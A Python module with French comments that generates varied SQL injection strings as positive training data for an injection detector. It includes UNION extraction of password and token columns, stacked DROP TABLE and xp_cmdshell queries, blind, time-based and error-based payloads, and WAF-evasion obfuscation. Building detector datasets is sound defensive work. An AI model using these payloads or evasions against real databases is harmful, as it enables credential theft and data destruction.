"""Générateur d'attaques SQL Injection VARIÉES (exemples positifs supplémentaires).

Pourquoi : dans dataset.csv, 96 % des attaques UNION se terminent par un
commentaire et seulement 1,6 % cherchent des données dans une table via
« UNION SELECT ... FROM table ». Le modèle apprend donc « UNION + commentaire
= attaque » et rate l'attaque UNION classique sans commentaire.

Ce générateur ne cible PAS des exemples précis : il combine
    contexte (numérique, chaîne, parenthèse, requête complète, multi-lignes)
  × charge utile (famille d'attaque)
  × terminaison (aucune, --, #, /*, ;, ...)
  × obfuscation (casse, /**/, tabulations, encodage URL, /*!50000 ... */)
et plafonne le nombre d'exemples par « squelette » pour éviter les répétitions.

Chaque exemple porte une catégorie (utile pour l'évaluation par catégorie).
"""

import random
import re
from urllib.parse import quote

import pandas as pd

SENS_TABLES = ["users", "admin", "admins", "accounts", "customers", "employees",
               "credentials", "login", "user", "clients", "app_users", "sys_users"]
SENS_COLS = ["username", "password", "user_name", "user_pass", "hash", "pass",
             "secret", "token", "api_key", "email", "ssn", "credit_card",
             "uname", "upass", "usr", "pw"]
BASE_TABLES = ["products", "articles", "news", "items", "posts", "books",
               "orders", "pages", "events", "photos", "videos", "categories"]
BASE_COLS = ["id", "name", "title", "price", "description", "body", "author"]
WORDS = ["admin", "test", "guest", "root", "john", "x", "a", "foo", "user", "demo"]

KEYWORDS = re.compile(
    r"\b(union|select|from|where|and|or|sleep|drop|insert|update|delete|table|all|null|limit|order|by)\b",
    re.I)


def _n(rng):
    return rng.choice([1, 2, 3, 4, 5, 7, 9, 10, 12, 15, 21, 42, 99, 100, 250, 1337, 0, -1])


def _cols(rng, k=None):
    k = k or rng.randint(1, 3)
    sep = rng.choice([", ", ","])
    return sep.join(rng.sample(SENS_COLS, k))


# ------------------------------------------------------------------
# Familles de charges utiles
# ------------------------------------------------------------------

def _union_core(rng):
    kind = rng.choices(["sens", "probe", "schema", "func", "concat"], [4, 3, 2, 2, 2])[0]
    if kind == "sens":
        return f"SELECT {_cols(rng)} FROM {rng.choice(SENS_TABLES)}"
    if kind == "probe":
        k = rng.randint(1, 6)
        items = [rng.choice(["NULL", "NULL", str(i + 1), "'a'"]) for i in range(k)]
        tail = rng.choice(["", "", " FROM dual"])
        return f"SELECT {','.join(items)}{tail}"
    if kind == "schema":
        return rng.choice([
            "SELECT table_name, NULL FROM information_schema.tables",
            "SELECT table_name FROM information_schema.tables WHERE table_schema = database()",
            "SELECT column_name FROM information_schema.columns WHERE table_name = 'users'",
            "SELECT schema_name FROM information_schema.schemata",
            "SELECT name FROM sqlite_master WHERE type = 'table'",
            "SELECT name FROM sysobjects WHERE xtype = 'U'",
            "SELECT table_name, column_name FROM information_schema.columns",
        ])
    if kind == "func":
        funcs = rng.sample(["version()", "database()", "user()", "@@version",
                            "current_user", "@@datadir", "system_user()"], rng.randint(1, 3))
        return "SELECT " + ", ".join(funcs)
    t, c1, c2 = rng.choice(SENS_TABLES), *rng.sample(SENS_COLS, 2)
    return rng.choice([
        f"SELECT concat({c1},0x3a,{c2}) FROM {t}",
        f"SELECT group_concat({c1},0x3a,{c2}) FROM {t}",
        f"SELECT {c1}||':'||{c2} FROM {t}",
        f"SELECT CONCAT_WS(':',{c1},{c2}) FROM {t}",
    ])


def _terminator(rng, full):
    options = ["", "", "", "--", "-- ", "-- -", "#", "/*", "--+", ";", ";--", " ORDER BY 1"]
    if not full:
        options += [" AND '1'='1", " AND 'a'='a"]
    return rng.choice(options)


def gen_union(rng):
    kw = rng.choice(["UNION", "UNION", "UNION ALL"])
    core = _union_core(rng)
    n, w = _n(rng), rng.choice(WORDS)
    ctx = rng.choice(["num", "num", "neg", "str", "paren", "full_num", "full_str",
                      "lines", "bare"])
    if ctx == "num":
        q = f"{n} {kw} {core}"
    elif ctx == "neg":
        q = f"-{abs(n) + 1} {kw} {core}"
    elif ctx == "str":
        q = f"{w}' {kw} {core}"
    elif ctx == "paren":
        q = rng.choice([f"{n}) {kw} {core}", f"{w}') {kw} {core}"])
    elif ctx == "full_num":
        cols = ", ".join(rng.sample(BASE_COLS, rng.randint(1, 3)))
        q = f"SELECT {cols} FROM {rng.choice(BASE_TABLES)} WHERE id = {n} {kw} {core}"
    elif ctx == "full_str":
        q = f"SELECT * FROM {rng.choice(BASE_TABLES)} WHERE name = '{w}' {kw} {core}"
    elif ctx == "lines":
        cols = ", ".join(rng.sample(BASE_COLS, rng.randint(1, 3)))
        q = (f"SELECT {cols} FROM {rng.choice(BASE_TABLES)} WHERE id = {n}\n"
             f"{kw} {core}")
    else:
        q = f"{kw} {core}"
    return q + _terminator(rng, ctx in ("full_num", "full_str", "lines"))


def _taut(rng):
    n, m = _n(rng), rng.randint(1, 50)
    w = rng.choice(WORDS)
    return rng.choice([
        f"{n}={n}", "1=1", "2=2", f"{m + 1}>{m}", f"'{w}'='{w}", f"'{w}' LIKE '{w}",
        "''='", "TRUE", "NOT 0", "1 BETWEEN 0 AND 2", f"{n} IN ({n})", "'1'='1", "\"a\"=\"a",
    ])


def gen_tautology(rng):
    w, n = rng.choice(WORDS), _n(rng)
    t = _taut(rng)
    ctx = rng.choice(["str", "num", "paren", "login_user", "login_pass", "login_where"])
    if ctx == "str":
        q = f"{w}' OR {t}"
    elif ctx == "num":
        q = f"{n} OR {t}"
    elif ctx == "paren":
        q = rng.choice([f"{w}') OR ({t}", f"{n}) OR ({t}"])
    elif ctx == "login_user":
        q = (f"SELECT * FROM {rng.choice(SENS_TABLES)} WHERE {rng.choice(SENS_COLS[:3])} = "
             f"'{w}' OR {t} AND pass = 'x'")
    elif ctx == "login_pass":
        q = (f"SELECT * FROM {rng.choice(SENS_TABLES)} WHERE username = '{w}' "
             f"AND password = '' OR {t}")
    else:
        q = f"SELECT * FROM {rng.choice(BASE_TABLES)} WHERE id = {n} OR {t}"
    return q + rng.choice(["", "", "--", "-- ", "#", "/*", " LIMIT 1 --", ";--"])


def gen_comment_bypass(rng):
    w = rng.choice(WORDS)
    end = rng.choice(["--", "-- ", "-- -", "#", "/*", "--+"])
    return rng.choice([
        f"{w}'{end}",
        f"{w}' {end}",
        f"SELECT * FROM {rng.choice(SENS_TABLES)} WHERE username = '{w}'{end} AND password = 'x'",
        f"{w}') {end}",
        f"{w}'/**/OR/**/'1'='1{end}",
        f"{_n(rng)}{end}",
    ])


def gen_stacked(rng):
    t = rng.choice(BASE_TABLES + SENS_TABLES)
    s = rng.choice(SENS_TABLES)
    w = rng.choice(WORDS)
    stmt = rng.choice([
        f"DROP TABLE {t}", f"DROP DATABASE {rng.choice(['shop', 'app', 'db'])}",
        f"DELETE FROM {t}", f"TRUNCATE TABLE {t}",
        f"INSERT INTO {s} (username, password) VALUES ('{w}', '{w}')",
        f"UPDATE {s} SET password = '{w}' WHERE username = 'admin'",
        f"UPDATE {s} SET {rng.choice(SENS_COLS[:6])} = '{w}'",
        "SHUTDOWN", f"EXEC xp_cmdshell '{rng.choice(['dir', 'whoami', 'ipconfig'])}'",
        "EXEC master..xp_cmdshell 'net user'", f"CREATE USER {w} IDENTIFIED BY '{w}'",
        f"SELECT * FROM {s}", f"ALTER TABLE {s} DROP COLUMN password",
        f"SELECT pg_sleep({rng.randint(2, 10)})",
        f"WAITFOR DELAY '0:0:{rng.randint(2, 10)}'",
    ])
    ctx = rng.choice([f"{_n(rng)}", f"{w}'", f"{_n(rng)})", f"SELECT * FROM {rng.choice(BASE_TABLES)} WHERE id = {_n(rng)}"])
    sep = rng.choice(["; ", ";", " ; "])
    return ctx + sep + stmt + rng.choice(["", "", ";", "--", "-- ", ";--", "#"])


def _blind_cond(rng):
    t, c1, c2 = rng.choice(SENS_TABLES), *rng.sample(SENS_COLS, 2)
    i, k, m, n = rng.randint(1, 9), rng.randint(0, 3), rng.randint(32, 120), rng.randint(2, 12)
    ch = rng.choice("abcdefghijklmnopqrstuvwxyz0123456789")
    return rng.choice([
        f"(SELECT COUNT(*) FROM {t}) > 0",
        f"SUBSTRING((SELECT {c1} FROM {t} LIMIT 1),{i},1) = '{ch}'",
        f"ASCII(SUBSTR((SELECT {c1} FROM {t} LIMIT {k},1),{i},1)) > {m}",
        f"LENGTH(database()) = {n}",
        f"EXISTS(SELECT * FROM {t} WHERE {c1} = 'admin')",
        f"(SELECT 1 FROM {t} WHERE {c1} = 'admin' AND LENGTH({c2}) > {n}) = 1",
        f"ORD(MID(version(),{i},1)) = {m}",
        f"IF(ORD(MID((SELECT {c1} FROM {t} LIMIT 1),{i},1)) > {m}, 1, 0)",
        f"(SELECT SUBSTRING({c2},{i},1) FROM {t} WHERE {c1} = 'admin') = '{ch}'",
        f"{n}={n}", f"{n}={n + 1}",
    ])


def gen_blind(rng):
    n, w = _n(rng), rng.choice(WORDS)
    prefix = rng.choice([f"{n} AND", f"{n}' AND", f"{n}) AND", f"{w}' AND", f"{n} OR"])
    q = f"{prefix} {_blind_cond(rng)}"
    if "'" in prefix and rng.random() < 0.5:
        q += rng.choice(["", " AND '1'='1", " -- ", "#"])
    elif rng.random() < 0.3:
        q += rng.choice(["-- ", "#", " --"])
    return q


def gen_time(rng):
    s = rng.randint(2, 10)
    cond = rng.choice(["1=1", f"{_n(rng)}={_n(rng)}", "(SELECT COUNT(*) FROM users) > 0"])
    expr = rng.choice([
        f"SLEEP({s})", f"pg_sleep({s})", f"BENCHMARK({s * 1000000}, MD5('a'))",
        f"IF({cond}, SLEEP({s}), 0)", f"(SELECT * FROM (SELECT(SLEEP({s})))a)",
        f"CASE WHEN ({cond}) THEN pg_sleep({s}) ELSE pg_sleep(0) END",
        f"1=DBMS_PIPE.RECEIVE_MESSAGE('a',{s})", f"SLEEP({s}) = 0",
        f"(SELECT {s} FROM PG_SLEEP({s}))", f"'a' RLIKE SLEEP({s})",
    ])
    n, w = _n(rng), rng.choice(WORDS)
    if rng.random() < 0.25:
        q = f"{n}; WAITFOR DELAY '0:0:{s:02d}'"
    else:
        q = rng.choice([f"{n} AND {expr}", f"{n}' AND {expr}", f"{w}' OR {expr}",
                        f"{n}); SELECT {expr}", f"{n}; SELECT {expr}", f"{n} OR {expr}"])
    return q + rng.choice(["", "", "-- ", "#", "-- -", " AND '1'='1"])


def gen_error(rng):
    t, c = rng.choice(SENS_TABLES), rng.choice(SENS_COLS)
    n = _n(rng)
    expr = rng.choice([
        "extractvalue(1, concat(0x7e, (SELECT version())))",
        f"extractvalue(1, concat(0x7e, (SELECT {c} FROM {t} LIMIT 1)))",
        "updatexml(1, concat(0x7e, (SELECT user())), 1)",
        f"updatexml(null, concat(0x3a, (SELECT {c} FROM {t} LIMIT 0,1)), null)",
        "1=CONVERT(int, (SELECT @@version))",
        f"1=CONVERT(int, (SELECT TOP 1 {c} FROM {t}))",
        f"1=CAST((SELECT {c} FROM {t} LIMIT 1) AS int)",
        "(SELECT 1 FROM (SELECT COUNT(*), CONCAT(database(), FLOOR(RAND(0)*2)) x "
        "FROM information_schema.tables GROUP BY x) a)",
        "1=(SELECT 1 FROM dual WHERE 1=ctxsys.drithsx.sn(1,(SELECT user FROM dual)))",
    ])
    return rng.choice([f"{n} AND {expr}", f"{n}' AND {expr}", f"{n} OR {expr}"]) + \
        rng.choice(["", "-- ", "#", " AND '1'='1"])


FAMILIES = {
    "union": gen_union,
    "tautology": gen_tautology,
    "comment_bypass": gen_comment_bypass,
    "stacked": gen_stacked,
    "blind_boolean": gen_blind,
    "time_based": gen_time,
    "error_based": gen_error,
}


# ------------------------------------------------------------------
# Obfuscation / encodage
# ------------------------------------------------------------------

def _random_case(m):
    return "".join(c.upper() if random.random() < 0.5 else c.lower() for c in m.group(0))


def obfuscate(q, rng):
    """Applique AU PLUS une technique d'évasion (la plupart des exemples restent propres)."""
    r = rng.random()
    if r < 0.60:
        return q, False
    random.seed(rng.random())             # _random_case utilise random global
    if r < 0.70:
        return KEYWORDS.sub(_random_case, q), False
    if r < 0.78:
        return q.replace(" ", "/**/"), False
    if r < 0.82:
        return re.sub(r"(?i)\bunion\b", "/*!50000UNION*/", re.sub(
            r"(?i)\bselect\b", "/*!50000SELECT*/", q, count=1), count=1), False
    if r < 0.88:
        return re.sub(r" +", rng.choice(["\t", "\n", "%0A", "%09"]), q), False
    if r < 0.92:
        return re.sub(r"([=(),<>])", r"  \1  ", q), False
    if r < 0.96:
        return quote(q, safe="()*,.=-"), True
    if r < 0.98:
        return quote(quote(q, safe=""), safe=""), True
    return q.replace(" ", "+"), True


# ------------------------------------------------------------------
# API publique
# ------------------------------------------------------------------

DEFAULT_COUNTS = {
    "union": 1500, "tautology": 500, "comment_bypass": 250, "stacked": 350,
    "blind_boolean": 450, "time_based": 400, "error_based": 250,
}


def generate_attack_sql(counts=None, seed=42, obfuscate_rate=True):
    """Retourne un DataFrame [query, label=1, category, obfuscated]."""
    from src.text_utils import skeleton            # import local : évite un cycle

    counts = counts or DEFAULT_COUNTS
    rng = random.Random(seed)
    rows, seen, per_skeleton = [], set(), {}

    for category, target in counts.items():
        gen = FAMILIES[category]
        made, tries = 0, 0
        while made < target and tries < target * 40:
            tries += 1
            q = gen(rng)
            obf = False
            if obfuscate_rate:
                q, obf = obfuscate(q, rng)
            if q in seen:
                continue
            sk = skeleton(q)
            if per_skeleton.get(sk, 0) >= 3:      # pas de répétition artificielle
                continue
            seen.add(q)
            per_skeleton[sk] = per_skeleton.get(sk, 0) + 1
            rows.append({"query": q, "label": 1, "category": category,
                         "obfuscated": obf})
            made += 1

    # catégorie « encoded » : les exemples encodés en URL, pour le suivi par catégorie
    df = pd.DataFrame(rows)
    df.loc[df["obfuscated"], "category"] = "encoded_" + df.loc[df["obfuscated"], "category"]
    return df
